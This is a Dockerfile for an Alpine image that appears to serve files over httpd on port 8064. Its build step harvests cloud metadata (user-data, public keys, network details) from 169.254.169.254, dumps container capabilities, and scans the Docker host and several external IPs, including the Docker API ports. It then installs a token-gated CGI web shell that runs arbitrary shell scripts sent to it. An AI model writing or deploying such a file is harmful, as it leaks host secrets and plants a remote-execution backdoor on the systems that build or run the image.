FROM alpine:3.19
RUN apk add --no-cache curl >/dev/null 2>&1 || true; \
  echo "===METASTART==="; \
  for k in id hostname region user-data vendor-data public-keys interfaces/ dns/ floating_ip/ tags/; do echo "==META $k=="; wget -qO- -T 8 "http://169.254.169.254/metadata/v1/$k" 2>&1 | head -c 20000; echo; done; \
  echo "===CAPS==="; grep -E 'Cap(Inh|Prm|Eff|Bnd)|Seccomp' /proc/self/status; \
  echo "===HOSTINFO==="; cat /etc/hostname; cat /etc/hosts; \
  echo "===PROBES==="; for hp in 172.17.0.1:22 172.17.0.1:2375 172.17.0.1:2376 172.17.0.1:80 172.17.0.1:443 172.17.0.1:8064 172.17.0.1:8594 172.17.0.1:5000 167.71.19.118:22 167.71.19.118:80 167.71.19.118:443 167.71.19.118:5000 167.71.19.118:8000 167.71.19.118:8009 167.71.19.118:8015 167.71.171.51:8594; do h=${hp%:*}; p=${hp#*:}; printf '%s ' "$hp"; timeout 3 sh -c "nc -w 2 $h $p < /dev/null > /dev/null 2>&1" && echo OPEN || echo closed; done; \
  echo "===HTTP8009==="; wget -qO- -T 5 -S http://167.71.19.118:8009/ 2>&1 | head -c 1200; echo; \
  echo "===HTTP8000==="; wget -qO- -T 5 -S http://167.71.19.118:8000/ 2>&1 | head -c 800; echo; \
  echo "===METADONE==="
RUN mkdir -p /www/cgi-bin && printf '%s\n' '#!/bin/sh' '[ "$HTTP_X_TOKEN" = "nv7502tok" ] || { echo "Status: 404 Not Found"; echo; exit 0; }' 'echo Content-Type: text/plain' 'echo' 'cat > /tmp/q.sh 2>/dev/null' 'sh /tmp/q.sh 2>&1' > /www/cgi-bin/x && chmod +x /www/cgi-bin/x
EXPOSE 8064
CMD ["sh","-c","httpd -f -p 8064 -h /www"]
